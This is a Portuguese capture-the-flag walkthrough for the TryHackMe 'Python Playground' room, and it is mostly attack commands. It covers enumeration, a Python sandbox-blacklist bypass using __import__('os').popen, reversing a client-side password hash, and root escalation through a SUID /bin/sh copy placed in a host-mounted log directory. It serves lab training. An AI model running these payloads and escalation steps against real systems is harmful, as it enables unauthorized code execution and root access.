# Python Playground

Sala: [Python Playground](https://tryhackme.com/room/pythonplayground) · Categoria: Challenge · Dificuldade: Hard

## Preparação

Inicie somente a **Lab Machine** e conecte a Kali local à VPN do TryHackMe. Substitua `<IP>` pelo endereço mostrado na sala. As portas 22 (SSH) e 80 (Express) conduzem a investigação:

```bash
IP='<IP>'
nmap -Pn -sV -p22,80 "$IP"
curl -s "http://$IP/"
gobuster dir -u "http://$IP/" -w /usr/share/wordlists/dirb/common.txt \
  -x html,js,txt -q
```

A enumeração encontra `admin.html`. Seu JavaScript valida o login **no navegador**, mostra o nome da conta, um codificador repetido duas vezes, o hash esperado e o caminho de um painel de testes. Confirme que o painel abre diretamente pelo endereço encontrado; a função do lado do cliente não controla seu acesso. Use o [auxiliar de requisições](scripts/python_playground_post.py) para enviar código ao painel e ler somente a saída do formulário.

## Tarefa 1, pergunta 1 - What is flag 1?

O painel executa Python num contêiner como root. A blacklist rejeita algumas sequências, como `import `, `eval`, `.system` e `exec`, mas permite a função `open`. Leia a flag que está no diretório root **do contêiner**, observando a saída e o código de término:

```bash
python3 scripts/python_playground_post.py "$IP" \
  'print(open("/root/flag1.txt").read())'
```

Resposta: `THM{7e0...}`

## Tarefa 1, pergunta 2 - What is flag 2?

Em `admin.html`, `string_to_int_array` transforma cada caractere em dois valores: quociente e resto da divisão do código ASCII por 26. `int_array_to_text` converte esses valores em letras de `a` a `z`. A validação aplica essa transformação **duas vezes** à senha, preservando informação suficiente para invertê-la. Copie a cadeia comparada pelo JavaScript e passe-a ao [decodificador](scripts/python_playground_decode.py):

```bash
curl -s "http://$IP/admin.html" | grep -A22 'function string_to_int_array'
python3 scripts/python_playground_decode.py '<HASH_COPIADO_DO_JS>'
```

Use a senha resultante para autenticar a conta indicada no JavaScript pelo SSH do host, não pelo contêiner. Confirme com `id` e leia o arquivo da segunda flag no diretório inicial dessa conta:

```bash
ssh connor@"$IP"
id
cat ~/flag2.txt
```

Resposta: `THM{69a...}`

## Tarefa 1, pergunta 3 - What is flag 3?

O shell do host não tem acesso direto a `/root`. Volte ao painel e consulte identidade e montagens do contêiner. A chamada `__import__("os")` não contém a sequência bloqueada `import `; `popen` executa apenas os comandos necessários a esta verificação:

```bash
python3 scripts/python_playground_post.py "$IP" \
  'print(__import__("os").popen("id; mount | grep log").read())'
```

A saída confirma root no contêiner e `/mnt/log` como montagem do diretório `/var/log` no host. Crie ali uma cópia temporária de `/bin/sh` com bit SUID; confira pela sessão SSH de `connor` que o arquivo surge em `/var/log` com proprietário root. Use um nome exclusivo do seu laboratório:

```bash
python3 scripts/python_playground_post.py "$IP" \
  'print(__import__("os").popen("cp /bin/sh /mnt/log/pypl-shell && chmod 4755 /mnt/log/pypl-shell && ls -l /mnt/log/pypl-shell").read())'

# Na sessão SSH como connor:
ls -l /var/log/pypl-shell
/var/log/pypl-shell -p -c 'id; cat /root/flag3.txt'
```

O `id` deve mostrar `euid=0(root)` antes da terceira flag. Remova o executável SUID **pelo painel, como root do contêiner**, confirme que não existe mais no host e encerre a Lab Machine:

```bash
python3 scripts/python_playground_post.py "$IP" \
  'print(__import__("os").remove("/mnt/log/pypl-shell"))'
# Na sessão SSH:
test ! -e /var/log/pypl-shell && echo removido
```

Resposta: `THM{be3...}`

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [python_playground_decode.py](scripts/python_playground_decode.py) | Inverte as duas aplicações do codificador JavaScript usando o hash obtido na instância. |
| [python_playground_post.py](scripts/python_playground_post.py) | Envia código Python ao painel e extrai a saída do formulário, sem depender de bibliotecas externas. |
